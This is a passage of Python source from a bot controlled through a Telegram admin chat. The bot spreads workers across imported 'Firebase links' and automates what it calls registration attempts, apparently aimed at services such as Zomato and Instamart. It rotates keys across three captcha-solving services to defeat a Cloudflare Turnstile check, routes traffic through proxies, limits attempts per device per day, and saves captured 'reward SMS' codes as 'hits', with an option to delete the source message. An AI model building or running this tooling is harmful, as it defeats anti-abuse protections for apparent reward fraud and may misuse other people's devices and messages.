def _tg_cmd_proxy():
    proxy = get_proxy()
    if not proxy:
        return "Proxy: not set\nSet one with /setproxy url or env GOLD_PROXY"
    return "Proxy: %s\nSource: %s" % (html.escape(_mask_proxy(proxy)), _tg_proxy_source())


def _tg_cmd_settings():
    lines = ["<b>Settings</b>"]
    lines.append("solver_mode: %s" % html.escape(str(get_solver_mode())))
    lines.append("token_budget: %s (used this run: %d)"
                 % (get_setting("token_budget", int), TOKENS_USED))
    lines.append("attempts_per_number: %s" % get_setting("attempts_per_number", int))
    lines.append("network_retries: %s" % get_setting("network_retries", int))
    lines.append("bigcity_daily_limit: %s" % get_setting("bigcity_daily_limit", int))
    lines.append("mark_devices: %s" % get_setting("mark_devices", bool))
    lines.append("zomato_enabled: %s | instamart_fallback: %s"
                 % (get_setting("zomato_enabled", bool),
                    get_setting("instamart_fallback", bool)))
    lines.append("reward_watch_seconds: %s" % get_setting("reward_watch_seconds", int))
    lines.append("delete_reward_sms: %s" % get_setting("delete_reward_sms", bool))
    lines.append("ssl_verify: %s" % get_setting("ssl_verify", bool))
    lines.append("proxy: %s" % html.escape(_mask_proxy(get_proxy())))
    lines.append("nocaptcha_key: %s" % _mask_secret(get_nocaptcha_key()))
    lines.append("sursolver_keys: %d set" % len(get_sursolver_keys()))
    lines.append("twocaptcha_key: %s"
                 % _mask_secret(TWOCAPTCHA_KEY or get_setting("twocaptcha_key", "")))
    lines.append("tg_bot_token: %s | tg_chat_id: set" % (
        "set" if _tg_token() else "not set"))
    return "\n".join(lines)


def _tg_handle_command(text, chat_id):
    parts = text.split(None, 1)
    cmd = parts[0].split("@")[0].lower()
    arg = parts[1].strip() if len(parts) > 1 else ""

    if cmd == "/cancel":
        _tg_clear_pending(chat_id)
        return "Cancelled."
    if cmd in ("/start", "/help"):
        return TG_HELP
    if cmd == "/status":
        return _tg_cmd_status()
    if cmd == "/links":
        return _tg_cmd_links()
    if cmd == "/instances":
        return _tg_cmd_instances()
    if cmd == "/logs":
        return _tg_cmd_logs()
    if cmd == "/hits":
        return _tg_cmd_hits()
    if cmd == "/proxy":
        return _tg_cmd_proxy()
    if cmd == "/settings":
        return _tg_cmd_settings()
    if cmd == "/dashboard":
        return "Dashboard: %s" % _TG_DASHBOARD_URL

    if cmd in ("/addlink", "/addlinks", "/bulkadd"):
        # /addlink accepts one URL or a pasted list (same message); /addlinks
        # and /bulkadd are the bulk form. All share add_firebase_links_bulk.
        if not arg:
            return ("Usage: /addlinks then paste all Firebase links, "
                    "one per line — or /addlink https://your-firebase-db-url")
        result = add_firebase_links_bulk(arg)
        if not result["added"] and not result["duplicates"]:
            bad = ", ".join(result["invalid"][:3])
            return ("No valid Firebase URL found in that message.%s"
                    % (" Skipped: %s" % bad if bad else "")
                    + " Paste links one per line, each starting with http(s).")
        if result["added"]:
            for url in result["added_urls"]:
                log("TG: Firebase link added via bot (%s)" % _mask_link(url))
            made = rebalance_instances()
            log("TG: bulk add — %d new, %d duplicates, %d invalid, "
                "%d total, re-sharded: %s"
                % (result["added"], result["duplicates"],
                   len(result["invalid"]), result["count"], made))
        else:
            made = False
            log("TG: bulk add — 0 new (%d duplicates), %d total"
                % (result["duplicates"], result["count"]))
        running = sorted(str(k) for k, v in RUNNING_FLAGS.items() if v)
        if not result["added"]:
            return ("All %d link(s) already added (%d total)."
                    % (result["duplicates"], result["count"]))
        return _bulk_add_report(result, made, running)

    if cmd == "/startall":
        if not load_instances():
            if load_firebase_links():
                auto_bootstrap()
            else:
                return "No instances and no links. Add a link first: /addlink url"
        start_all_instances()
        running = sorted(str(k) for k, v in RUNNING_FLAGS.items() if v)
        return "Workers started. Running: %s" % (", ".join(running) if running else "none")

    if cmd == "/stopall":
        stopped = [str(k) for k, v in RUNNING_FLAGS.items() if v]
        for k in list(RUNNING_FLAGS.keys()):
            RUNNING_FLAGS[k] = False
        return "Workers stopped (%d were running)." % len(stopped)

    if cmd == "/setproxy":
        if "://" not in arg:
            return "Usage: /setproxy http://user:pass@host:port"
        if any(os.environ.get(k, "").strip()
               for k in ("RAILWAY_PROXY", "PROXY_URL", "GOLD_PROXY")):
            return ("Env proxy is set on the host and overrides settings, "
                    "so /setproxy would have no effect until that env var "
                    "is removed. Proxy now: %s" % html.escape(_mask_proxy(get_proxy())))
        settings = load_settings()
        settings["proxy"] = arg
        save_settings(settings)
        log("TG: proxy saved via bot (%s)" % _mask_proxy(arg))
        return ("Proxy saved: %s\nTakes effect for new worker cycles and "
                "new sessions without a restart."
                % html.escape(_mask_proxy(arg)))

    if cmd == "/clearproxy":
        settings = load_settings()
        settings["proxy"] = ""
        save_settings(settings)
        log("TG: proxy cleared via bot")
        return "Proxy cleared from settings."

    return "Unknown command.\n" + TG_HELP


def _tg_handle_callback(update):
    """Inline-button tap. Admin-only; others get no reply at all.
    Gdx edit() style: the tapped message is EDITED in place; a fresh
    message is sent only if the edit really fails."""
    cb = update.get("callback_query") or {}
    msg = cb.get("message") or {}
    chat = msg.get("chat") or {}
    frm = cb.get("from") or {}
    chat_id = str(chat.get("id") or frm.get("id") or "")
    if chat_id != _tg_admin_chat_id():
        return
    # Answer promptly so Telegram clears the spinner on the button.
    if cb.get("id"):
        _tg_post("answerCallbackQuery", {"callback_query_id": cb.get("id")})
    message_id = msg.get("message_id")
    data = str(cb.get("data") or "").strip().lower()

    def show(text, keyboard, ensure_kb=True):
        """Edit the tapped message; fresh message only if edit fails.
        GDX pattern: if the reply keyboard was never sent in this run
        (e.g. the user tapped an old inline button after a restart
        without /start), follow up ONCE with a short Main Menu message
        carrying it. It is tracked in _TG_KB_SENT, so later callbacks
        do not spam another keyboard message — the keyboard rides on
        message replies and inline edits stay edits."""
        if not _tg_edit_message(chat_id, message_id, text, keyboard):
            _tg_reply(chat_id, text, reply_markup=keyboard)
        if ensure_kb and str(chat_id) not in _TG_KB_SENT:
            _tg_send_command_keyboard(chat_id, "🏠 Main Menu")

    if data in ("home", "back"):
        show(TG_HELP, _tg_main_keyboard())
        return
    if data == "cancel":
        _tg_clear_pending(chat_id)
        show("Cancelled.", _tg_main_keyboard())
        return
    if data == "addlink":
        _tg_set_pending(chat_id, "addlink")
        show("Firebase link bhejo (https://...firebaseio.com):",
             _tg_cancel_keyboard(), ensure_kb=False)
        return
    if data == "setproxy":
        _tg_set_pending(chat_id, "setproxy")
        show("Proxy URL bhejo (http://user:pass@host:port):",
             _tg_cancel_keyboard(), ensure_kb=False)
        return
    if data == "addlinks":
        _tg_set_pending(chat_id, "addlinks")
        show("Saare Firebase links paste karo — ek line me ek link "
             "(plain URLs ya Nexus 'URL:' blocks, jitne chahe):",
             _tg_cancel_keyboard(), ensure_kb=False)
        return
    if data.startswith("link:"):
        # Per-link detail, Gdx browse style: tap a link to open it.
        try:
            idx = int(data.split(":", 1)[1])
            url = load_firebase_links()[idx]
        except (ValueError, IndexError):
            show("Link nahi mila.", _tg_links_keyboard(load_firebase_links()))
            return
        text = ("<b>Firebase link #%d</b>\n%s\n\nTap Back to go back to "
                "the links list." % (idx, html.escape(_mask_link(url))))
        kb = {"inline_keyboard": [
            [{"text": "⬅️ Back", "callback_data": "links"},
             {"text": "🏠 Home", "callback_data": "home"}],
        ]}
        show(text, kb)
        return
    if data.startswith("inst:"):
        inst_id = data.split(":", 1)[1]
        inst = next((x for x in load_instances()
                     if str(x.get("id")) == inst_id), None)
        if inst is None:
            show("Instance nahi mila.", _tg_instances_keyboard(load_instances()))
            return
        state = "Running" if RUNNING_FLAGS.get(inst_id, False) else "Stopped"
        text = ("<b>Instance #%s</b>\nRange: %s-%s\nState: %s"
                % (inst.get("id"), inst.get("start_idx"),
                   inst.get("end_idx"), state))
        kb = {"inline_keyboard": [
            [{"text": "⬅️ Back", "callback_data": "instances"},
             {"text": "🏠 Home", "callback_data": "home"}],
        ]}
        show(text, kb)
        return
    if data in ("status", "links", "instances", "startall", "stopall",
                "logs", "hits", "settings", "proxy", "clearproxy"):
        try:
            reply = _tg_handle_command("/" + data, chat_id)
        except Exception as exc:
            log("TG callback error: %s" % exc, "ERROR")
            reply = "Command failed: %s" % html.escape(str(exc)[:200])
        if data == "links":
            # List view: each link is its own tappable button.
            links = load_firebase_links()
            kb = _tg_links_keyboard(links) if links else _tg_nav_keyboard()
            # Clear Proxy lives on the Proxy view; keep Links clean.
            show(reply, kb)
        elif data == "instances":
            instances = load_instances()
            kb = _tg_instances_keyboard(instances) if instances \
                else _tg_nav_keyboard()
            show(reply, kb)
        elif data == "proxy":
            # Proxy view keeps Clear Proxy reachable as a button.
            kb = {"inline_keyboard": [
                [{"text": "🔑 Set Proxy", "callback_data": "setproxy"},
                 {"text": "🧹 Clear Proxy", "callback_data": "clearproxy"}],
                [{"text": "⬅️ Back", "callback_data": "back"},
                 {"text": "🏠 Home", "callback_data": "home"}],
            ]}
            show(reply, kb)
        elif data in ("startall", "stopall", "clearproxy"):
            # Action results go back to the main menu.
            show(reply, _tg_main_keyboard())
        else:
            # Detail views (Status / Logs / Hits / Settings): Back / Home.
            show(reply, _tg_nav_keyboard())
        return
    show("Unknown button.\n" + TG_HELP, _tg_main_keyboard())


def _tg_handle_pending_input(text, chat_id):
    """Admin's next plain message after tapping Add Link / Set Proxy."""
    entry = _tg_get_pending(chat_id)
    if not entry:
        return None
    kind = entry.get("kind")
    _tg_clear_pending(chat_id)
    value = text.strip()
    if kind == "addlink":
        if not value.startswith("http"):
            return ("Link save nahi hua - URL http(s) se shuru hona chahiye. "
                    "Dobara Add Link dabao aur sahi Firebase URL bhejo.")
        reply = _tg_handle_command("/addlink " + value, chat_id)
    elif kind == "addlinks":
        # Bulk paste: the whole next message (many lines) is the list.
        # add_firebase_links_bulk reports added / duplicates / invalid.
        if "http" not in value:
            return ("Koi valid Firebase URL nahi mila - links ek line me "
                    "ek, http(s) se shuru hone chahiye. Dobara Bulk Add "
                    "dabao aur sahi list bhejo.")
        reply = _tg_handle_command("/addlinks " + value, chat_id)
    elif kind == "setproxy":
        if "://" not in value:
            return ("Proxy save nahi hua - URL me :// hona chahiye, "
                    "jaise http://user:pass@host:port. Dobara Set Proxy dabao.")
        reply = _tg_handle_command("/setproxy " + value, chat_id)
    else:
        return None
    return reply


def _tg_handle_update(update):
    # Inline-button taps arrive as callback_query, not as a message.
    if update.get("callback_query"):
        try:
            _tg_handle_callback(update)
        except Exception as exc:
            log("TG callback error: %s" % exc, "ERROR")
        return
    msg = update.get("message") or update.get("edited_message") or {}
    chat = msg.get("chat") or {}
    # Admin-only: any other chat is ignored silently, with no reply.
    if str(chat.get("id", "")) != _tg_admin_chat_id():
        return
    chat_id = str(chat.get("id", ""))
    text = str(msg.get("text") or "").strip()
    if not text:
        return
    # /cancel clears a pending Add Link / Set Proxy wait.
    if text.split(None, 1)[0].split("@")[0].lower() == "/cancel":
        _tg_clear_pending(chat_id)
        _tg_reply_keyboard(chat_id, "Cancelled.")
        return
    # Persistent reply-keyboard tap: the button text arrives as a message.
    # Checked BEFORE pending input, so tapping a command always wins over
    # a half-finished Add Link / Set Proxy prompt.
    if text in _TG_KEYBOARD_COMMANDS:
        _tg_clear_pending(chat_id)
        action = _TG_KEYBOARD_COMMANDS[text]
        try:
            reply = _tg_handle_command(action, chat_id)
        except Exception as exc:
            log("TG command error: %s" % exc, "ERROR")
            reply = "Command failed: %s" % html.escape(str(exc)[:200])
        if reply:
            _tg_reply_keyboard(chat_id, reply)
        return
    # Plain text while waiting for a link / proxy value.
    if not text.startswith("/"):
        reply = _tg_handle_pending_input(text, chat_id)
        if reply is not None:
            _tg_reply_keyboard(chat_id, reply)
        return
    # /addlink or /setproxy with no argument: ask for the value next.
    parts = text.split(None, 1)
    cmd = parts[0].split("@")[0].lower()
    if cmd == "/addlink" and len(parts) < 2:
        _tg_set_pending(chat_id, "addlink")
        _tg_reply(chat_id, "Firebase link bhejo (https://...firebaseio.com):",
                  reply_markup=_tg_cancel_keyboard())
        return
    if cmd in ("/addlinks", "/bulkadd") and len(parts) < 2:
        _tg_set_pending(chat_id, "addlinks")
        _tg_reply(chat_id, "Saare Firebase links paste karo — ek line me "
                           "ek link (plain URLs ya Nexus 'URL:' blocks):",
                  reply_markup=_tg_cancel_keyboard())
        return
    if cmd == "/setproxy" and len(parts) < 2:
        _tg_set_pending(chat_id, "setproxy")
        _tg_reply(chat_id, "Proxy URL bhejo (http://user:pass@host:port):",
                  reply_markup=_tg_cancel_keyboard())
        return
    try:
        reply = _tg_handle_command(text, chat_id)
    except Exception as exc:
        log("TG command error: %s" % exc, "ERROR")
        reply = "Command failed: %s" % html.escape(str(exc)[:200])
    if not reply:
        return
    if cmd in ("/start", "/help"):
        # GDX pattern (see on_access_granted): the menu message carries
        # the inline keyboard (with the 📱 Open Dashboard web_app button),
        # and a second message carries the reply keyboard — a message can
        # only have one reply_markup, so they cannot ride on the same one.
        _tg_reply_inline(chat_id, reply)
        _tg_send_command_keyboard(
            chat_id, "📋 Main Menu — tap a button below to run it.")
    elif cmd == "/dashboard":
        # Keep the web_app button on this reply.
        _tg_reply_inline(chat_id, reply)
    else:
        # Every other plain-message reply carries the GDX main-menu
        # reply keyboard, exactly like GDX.
        _tg_reply_keyboard(chat_id, reply)


def _tg_poll_loop():
    """Long-poll getUpdates forever. Sleeps quietly until token+chat are set."""
    offset = None
    last_error_log = 0
    while True:
        try:
            if not _tg_token() or not _tg_admin_chat_id():
                time.sleep(30)
                continue
            params = {"timeout": 30}
            if offset is not None:
                params["offset"] = offset
            r = requests.get("https://api.telegram.org/bot%s/getUpdates"
                             % _tg_token(), params=params, timeout=35)
            data = r.json()
            if not data.get("ok"):
                # 409 = another polling instance holds this token;
                # 401 = bad/revoked token. Back off instead of spamming.
                now = time.time()
                if now - last_error_log > 300:
                    log("TG polling paused: %s"
                        % str(data.get("description", ""))[:120], "ERROR")
                    last_error_log = now
                time.sleep(30)
                continue
            for update in data.get("result") or []:
                try:
                    offset = int(update.get("update_id", 0)) + 1
                    _tg_handle_update(update)
                except Exception as exc:
                    log("TG update error: %s" % exc, "ERROR")
        except Exception as exc:
            log("TG polling error: %s" % exc, "ERROR")
            time.sleep(10)



# ─── File Helpers ───────────────────────────────────────────────────────────

def parse_firebase_links(raw):
    """Accept plain URLs, one per line, or Nexus 'URL: <db>' export blocks."""
    urls = []
    text = raw
    if isinstance(raw, list):
        text = "\n".join(str(x) for x in raw)
    for line in str(text or "").splitlines():
        line = line.strip()
        if not line:
            continue
        if line.upper().startswith("URL:"):
            line = line.split(":", 1)[1].strip()
        line = line.rstrip("/")
        if line.startswith("http") and line not in urls:
            urls.append(line)
    return urls


def load_firebase_links():
    """Load Firebase URLs from link.txt (plain or Nexus export format)."""
    if not os.path.exists(LINKS_FILE):
        return []
    try:
        with open(LINKS_FILE, "r", encoding="utf-8", errors="replace") as handle:
            return parse_firebase_links(handle.read())
    except Exception:
        return []


def add_firebase_links_bulk(raw):
    """Append many Firebase URLs at once (one per line, space-separated,
    or Nexus 'URL: <db>' blocks). Existing links are NEVER wiped.

    Returns a dict: added (count), duplicates (count), invalid (list of
    the non-URL lines that were skipped, truncated), count (total links
    now). Only genuinely new, valid URLs are written to link.txt."""
    existing = load_firebase_links()
    existing_set = set(existing)
    candidates = parse_firebase_links(raw)
    added_urls = []
    duplicates = 0
    for url in candidates:
        if url in existing_set:
            duplicates += 1
        else:
            added_urls.append(url)
            existing_set.add(url)
    # Lines that parse_firebase_links ignored: non-empty lines that are
    # not a URL (after stripping an optional "URL:" prefix).
    invalid = []
    text = raw
    if isinstance(text, list):
        text = "\n".join(str(x) for x in text)
    for line in str(text or "").splitlines():
        stripped = line.strip()
        if not stripped:
            continue
        if stripped.upper().startswith("URL:"):
            stripped = stripped.split(":", 1)[1].strip()
        if not stripped.startswith("http"):
            if stripped[:80] not in invalid:
                invalid.append(stripped[:80])
    if added_urls:
        urls = existing + added_urls
        with open(LINKS_FILE, "w", encoding="utf-8") as handle:
            handle.write("\n".join(urls))
    return {"added": len(added_urls), "added_urls": added_urls,
            "duplicates": duplicates, "invalid": invalid,
            "count": len(existing) + len(added_urls)}


def _bulk_add_report(result, resharded, running):
    """One Telegram/dashboard-friendly summary for a bulk add."""
    lines = ["✅ Added %d new link(s) — %d total."
             % (result["added"], result["count"])]
    if result["duplicates"]:
        lines.append("Duplicates skipped: %d" % result["duplicates"])
    if result["invalid"]:
        shown = result["invalid"][:5]
        lines.append("Invalid lines skipped (%d): %s"
                     % (len(result["invalid"]),
                        ", ".join(shown)))
        if len(result["invalid"]) > 5:
            lines.append("…and %d more invalid line(s)."
                         % (len(result["invalid"]) - 5))
    if result["added"]:
        lines.append("Workers re-sharded over all links: %s"
                     % ("yes" if resharded else "no"))
        lines.append("Running: %s"
                     % (", ".join(running) if running else "none"))
    return "\n".join(lines)


def save_hit(hit):
    with hits_lock:
        hits.append(hit)
        try:
            existing = []
            if os.path.exists(HITS_FILE):
                with open(HITS_FILE, "r", encoding="utf-8") as handle:
                    existing = json.load(handle)
            existing.append(hit)
            with open(HITS_FILE, "w", encoding="utf-8") as handle:
                json.dump(existing, handle, indent=2, ensure_ascii=False)
        except Exception as exc:
            log("hit save error: %s" % exc, "ERROR")


def load_hits():
    if not os.path.exists(HITS_FILE):
        return []
    try:
        with open(HITS_FILE, "r", encoding="utf-8") as handle:
            data = json.load(handle)
            return data if isinstance(data, list) else []
    except Exception:
        return []


def today_key():
    """IST calendar date as YYYY-MM-DD; the rollover point is 00:00 IST."""
    return datetime.now(IST).strftime("%Y-%m-%d")


STATS_LOCK = threading.Lock()


def load_stats():
    """Return the whole stats dict from the volume. Caller holds STATS_LOCK."""
    try:
        if os.path.exists(STATS_FILE):
            with open(STATS_FILE, "r", encoding="utf-8") as handle:
                data = json.load(handle)
            if isinstance(data, dict):
                return data
    except Exception:
        pass
    return {}


def today_stats():
    """Tries/wins/none for today; a new IST date starts at zero automatically."""
    data = load_stats()
    return data.get(today_key(), {"tries": 0, "wins": 0, "none": 0})


def record_attempt(outcome=None):
    """Count one registration attempt. outcome: 'win' or 'none'."""
    with STATS_LOCK:
        data = load_stats()
        key = today_key()
        entry = data.setdefault(key, {"tries": 0, "wins": 0, "none": 0})
        entry["tries"] = int(entry.get("tries", 0)) + 1
        if outcome == "win":
            entry["wins"] = int(entry.get("wins", 0)) + 1
        elif outcome == "none":
            entry["none"] = int(entry.get("none", 0)) + 1
        for old in sorted(data.keys())[:-7]:
            data.pop(old, None)
        try:
            with open(STATS_FILE, "w", encoding="utf-8") as handle:
                json.dump(data, handle, indent=2)
        except Exception as exc:
            log("stats save error: %s" % exc, "ERROR")


def record_outcome(outcome):
    """Increment wins/none for an already-counted attempt."""
    with STATS_LOCK:
        data = load_stats()
        entry = data.setdefault(today_key(), {"tries": 0, "wins": 0, "none": 0})
        if outcome in ("win", "none"):
            entry[outcome] = int(entry.get(outcome, 0)) + 1
        try:
            with open(STATS_FILE, "w", encoding="utf-8") as handle:
                json.dump(data, handle, indent=2)
        except Exception:
            pass


def load_device_marks():
    """Return {date: [device_id, ...]} from the volume."""
    with DEVICE_MARKS_LOCK:
        try:
            if os.path.exists(DEVICE_MARKS_FILE):
                with open(DEVICE_MARKS_FILE, "r", encoding="utf-8") as handle:
                    data = json.load(handle)
                if isinstance(data, dict):
                    return data
        except Exception:
            pass
    return {}


def device_marked_today(device_id):
    return str(device_id) in load_device_marks().get(today_key(), [])


def mark_device_used_today(device_id):
    """Persist a device under today's IST date. Older dates are pruned."""
    with DEVICE_MARKS_LOCK:
        try:
            data = {}
            if os.path.exists(DEVICE_MARKS_FILE):
                with open(DEVICE_MARKS_FILE, "r", encoding="utf-8") as handle:
                    loaded = json.load(handle)
                if isinstance(loaded, dict):
                    data = loaded
            key = today_key()
            devices = data.setdefault(key, [])
            if str(device_id) not in devices:
                devices.append(str(device_id))
            # keep only the last 7 calendar dates
            for old in sorted(data.keys())[:-7]:
                data.pop(old, None)
            with open(DEVICE_MARKS_FILE, "w", encoding="utf-8") as handle:
                json.dump(data, handle, indent=2)
        except Exception as exc:
            log("device mark save error: %s" % exc, "ERROR")


def attach_reward_sms(hit, text, msg_key):
    """Persist the SMS code into the saved hit before deleting the source message."""
    if not hit:
        return
    record = {
        "text": text,
        "message_key": str(msg_key),
        "received_at": datetime.now(IST).isoformat(),
    }
    stamp = hit.get("timestamp")
    with hits_lock:
        for entry in hits:
            if entry.get("timestamp") == stamp:
                entry["reward_sms"] = record
                break
        try:
            existing = []
            if os.path.exists(HITS_FILE):
                with open(HITS_FILE, "r", encoding="utf-8") as handle:
                    existing = json.load(handle)
            for entry in existing:
                if entry.get("timestamp") == stamp:
                    entry["reward_sms"] = record
                    break
            else:
                saved = dict(hit)
                saved["reward_sms"] = record
                existing.append(saved)
            with open(HITS_FILE, "w", encoding="utf-8") as handle:
                json.dump(existing, handle, indent=2, ensure_ascii=False)
        except Exception as exc:
            log("reward SMS save error: %s" % exc, "ERROR")


def load_settings():
    if os.path.exists(SETTINGS_FILE):
        try:
            with open(SETTINGS_FILE, "r", encoding="utf-8") as handle:
                return json.load(handle)
        except Exception:
            pass
    return {"proxy": ""}


def get_proxy():
    """Railway env var wins; settings.json is the local/dashboard fallback."""
    for key in ("RAILWAY_PROXY", "PROXY_URL", "GOLD_PROXY"):
        value = os.environ.get(key, "").strip()
        if value:
            return value
    return load_settings().get("proxy", "")


def get_solver_mode():
    """Live-overridable solver mode: settings.json wins for dashboard edits."""
    try:
        value = str(load_settings().get("solver_mode", "")).strip().lower()
    except Exception:
        value = ""
    return value or SOLVER_MODE or "auto"


def get_sursolver_keys():
    """Parse the SurSolver key pool from env or settings.json."""
    raw = (os.environ.get("SURSOLVER_KEYS", "").strip()
           or ENV_VALUES.get("SURSOLVER_KEYS", "").strip())
    keys = []
    if raw:
        keys = [k.strip() for k in re.split(r"[,\s]+", raw) if k.strip()]
    if not keys:
        try:
            saved = load_settings().get("sursolver_keys", "")
        except Exception:
            saved = ""
        if isinstance(saved, list):
            keys = [str(k).strip() for k in saved if str(k).strip()]
        elif isinstance(saved, str):
            keys = [k.strip() for k in re.split(r"[,\s]+", saved) if k.strip()]
    # de-duplicate, preserve order
    seen = set()
    return [k for k in keys if not (k in seen or seen.add(k))]


def get_setting(key, cast=None):
    """Read a setting live from settings.json, falling back to DEFAULTS."""
    value = load_settings().get(key, DEFAULTS.get(key))
    if value is None:
        value = DEFAULTS.get(key)
    if cast is int:
        try:
            return int(value)
        except (TypeError, ValueError):
            return int(DEFAULTS.get(key, 0))
    if cast is bool:
        if isinstance(value, bool):
            return value
        return str(value).strip().lower() in ("1", "true", "yes", "on")
    if cast is list:
        if isinstance(value, list):
            return value
        if isinstance(value, str):
            return [k.strip() for k in re.split(r"[,\s]+", value) if k.strip()]
        return list(DEFAULTS.get(key, []))
    return value


def get_nocaptcha_key():
    return (NOCAPTCHA_KEY or str(get_setting("nocaptcha_key", "")).strip()
            or str(DEFAULTS["nocaptcha_key"]).strip())


def key_label(key):
    """Never log a full solver key."""
    text = str(key)
    if len(text) <= 12:
        return text[:4] + "..."
    return text[:8] + "..." + text[-4:]


def utc_day_key():
    return datetime.now(timezone.utc).strftime("%Y-%m-%d")


def sur_key_state(key):
    """Return the per-key state, creating it on first use."""
    with SURSOLVER_POOL_LOCK:
        if key not in SURSOLVER_KEY_STATE:
            SURSOLVER_KEY_STATE[key] = {"exhausted_day": None, "lock": threading.Lock()}
        return SURSOLVER_KEY_STATE[key]


def mark_sur_key_exhausted(key):
    state = sur_key_state(key)
    state["exhausted_day"] = utc_day_key()
    log("SurSolver key %s exhausted for UTC day %s" % (key_label(key), utc_day_key()), "ERROR")


def sur_key_usable(key):
    return sur_key_state(key).get("exhausted_day") != utc_day_key()


def solve_with_nocaptcha():
    """Solve one token via NoCaptchaAI. Returns (token, ua) or None on any error."""
    global NOCAPTCHA_USED, LAST_SOLVER_PROVIDER
    key = get_nocaptcha_key()
    if not key:
        return None
    try:
        created = requests.post(NOCAPTCHA_CREATE_URL, json={
            "clientKey": key,
            "task": {
                "type": "AntiTurnstileTask",
                "websiteURL": TURNSTILE_URL,
                "websiteKey": TURNSTILE_SITEKEY,
            },
        }, timeout=20).json()
        if created.get("errorId") not in (0, None) or not created.get("taskId"):
            log("NoCaptchaAI create failed (key %s): %s"
                % (key_label(key), str(created)[:200]), "ERROR")
            return None
        task_id = created.get("taskId")
        for _ in range(NOCAPTCHA_MAX_POLLS):
            time.sleep(NOCAPTCHA_POLL_SECONDS)
            result = requests.post(NOCAPTCHA_RESULT_URL, json={
                "clientKey": key, "taskId": task_id,
            }, timeout=20).json()
            if result.get("errorId") not in (0, None):
                log("NoCaptchaAI task error (key %s): %s"
                    % (key_label(key), str(result)[:200]), "ERROR")
                return None
            if result.get("status") == "ready":
                token = (result.get("solution") or {}).get("token", "")
                if token:
                    NOCAPTCHA_USED += 1
                    LAST_SOLVER_PROVIDER = "nocaptcha"
                    log("NoCaptchaAI token solved via %s (used %d)"
                        % (key_label(key), NOCAPTCHA_USED))
                    return token, UA  # not bound to a special UA
                return None
            if result.get("status") not in ("processing", "idle"):
                log("NoCaptchaAI unexpected status: %s" % result.get("status"), "ERROR")
                return None
    except Exception as exc:
        log("NoCaptchaAI error (key %s): %s" % (key_label(key), exc), "ERROR")
    return None


def solve_with_sursolver():
    """Rotate through the SurSolver key pool, respecting 1 task per account.

    Returns (token, user_agent) on success or None when no key can solve.
    """
    global SURSOLVER_CURSOR, SURSOLVER_USED, LAST_SOLVER_PROVIDER
    keys = get_sursolver_keys()
    if not keys:
        return None

    deadline = time.time() + SURSOLVER_WAIT_SECONDS
    first_round = True
    while time.time() < deadline or first_round:
        first_round = False
        with SURSOLVER_POOL_LOCK:
            start = SURSOLVER_CURSOR % len(keys)
            order = keys[start:] + keys[:start]

        for key in order:
            if not sur_key_usable(key):
                continue
            state = sur_key_state(key)
            if not state["lock"].acquire(blocking=False):
                continue  # this account already has a task in flight
            try:
                created = requests.post(SURSOLVER_CREATE_URL, json={
                    "clientKey": key,
                    "task": {
                        "type": "TurnstileTokenProxyLess",
                        "websiteURL": TURNSTILE_URL,
                        "websiteKey": TURNSTILE_SITEKEY,
                        "userAgent": SURSOLVER_UA,
                    },
                }, timeout=20).json()
                if created.get("errorId") != 0:
                    code = created.get("errorCode")
                    desc = created.get("errorDescription", "")
                    if code == "ERROR_ZERO_BALANCE":
                        mark_sur_key_exhausted(key)
                    elif code == "ERROR_NO_SLOT_AVAILABLE":
                        pass  # another task on this account; try next key
                    else:
                        log("SurSolver key %s create failed: %s %s"
                            % (key_label(key), code, str(desc)[:120]), "ERROR")
                    continue

                task_id = created.get("taskId")
                for _ in range(SURSOLVER_MAX_POLLS):
                    time.sleep(SURSOLVER_POLL_SECONDS)
                    result = requests.post(SURSOLVER_RESULT_URL, json={
                        "clientKey": key, "taskId": task_id,
                    }, timeout=20).json()
                    if result.get("errorId") != 0:
                        code = result.get("errorCode")
                        if code == "ERROR_ZERO_BALANCE":
                            mark_sur_key_exhausted(key)
                        else:
                            log("SurSolver key %s task error: %s"
                                % (key_label(key), code), "ERROR")
                        break
                    if result.get("status") == "ready":
                        token = (result.get("solution") or {}).get("token", "")
                        if token:
                            with SURSOLVER_POOL_LOCK:
                                SURSOLVER_CURSOR = (keys.index(key) + 1) % len(keys)
                                SURSOLVER_USED += 1
                                used = SURSOLVER_USED
                            LAST_SOLVER_PROVIDER = "sursolver"
                            log("SurSolver token solved via %s (used %d)"
                                % (key_label(key), used))
                            return token, SURSOLVER_UA
                        break
                    if result.get("status") not in ("processing", "idle"):
                        break
            except Exception as exc:
                log("SurSolver key %s error: %s" % (key_label(key), exc), "ERROR")
            finally:
                state["lock"].release()

        if not any(sur_key_usable(k) for k in keys):
            break
        time.sleep(1)
    return None


def solve_with_2captcha():
    """Solve one Turnstile token via 2captcha. Returns (token, user_agent)."""
    global TOKENS_USED
    if not TWOCAPTCHA_KEY:
        raise RuntimeError("TWOCAPTCHA_KEY is not set in .env or environment")
    with TOKEN_LOCK:
        if TOKENS_USED >= get_setting("token_budget", int):
            raise RuntimeError("2captcha token budget exhausted: %d"
                               % get_setting("token_budget", int))

    task = {
        "type": "TurnstileTaskProxyless",
        "websiteURL": TURNSTILE_URL,
        "websiteKey": TURNSTILE_SITEKEY,
    }
    proxy = get_proxy()
    if proxy:
        parsed = urllib.parse.urlparse(proxy)
        task = {
            "type": "TurnstileTask",
            "websiteURL": TURNSTILE_URL,
            "websiteKey": TURNSTILE_SITEKEY,
            "proxyType": "http",
            "proxyAddress": parsed.hostname or "",
            "proxyPort": parsed.port or 80,
        }
        if parsed.username:
            task["proxyLogin"] = urllib.parse.unquote(parsed.username)
        if parsed.password:
            task["proxyPassword"] = urllib.parse.unquote(parsed.password)

    created = requests.post(TWOCAPTCHA_CREATE_URL, json={
        "clientKey": TWOCAPTCHA_KEY, "task": task,
    }, timeout=20).json()
    if created.get("errorId") != 0:
        raise RuntimeError("2captcha createTask failed: %s" % created.get("errorDescription", created))

    task_id = created.get("taskId")
    for _ in range(40):
        time.sleep(3)
        result = requests.post(TWOCAPTCHA_RESULT_URL, json={
            "clientKey": TWOCAPTCHA_KEY, "taskId": task_id,
        }, timeout=20).json()
        if result.get("errorId") != 0:
            raise RuntimeError("2captcha getTaskResult failed: %s"
                               % result.get("errorDescription", result))
        if result.get("status") == "ready":
            token = (result.get("solution") or {}).get("token", "")
            if not token:
                raise RuntimeError("2captcha returned no token")
            with TOKEN_LOCK:
                TOKENS_USED += 1
                used = TOKENS_USED
            LAST_SOLVER_PROVIDER = "2captcha"
            log("2captcha token solved (cost %s, used %d/%d)"
                % (result.get("cost", "?"), used, get_setting("token_budget", int)))
            return token, UA  # 2captcha tokens are not bound to a specific UA
    raise RuntimeError("2captcha solve timed out")


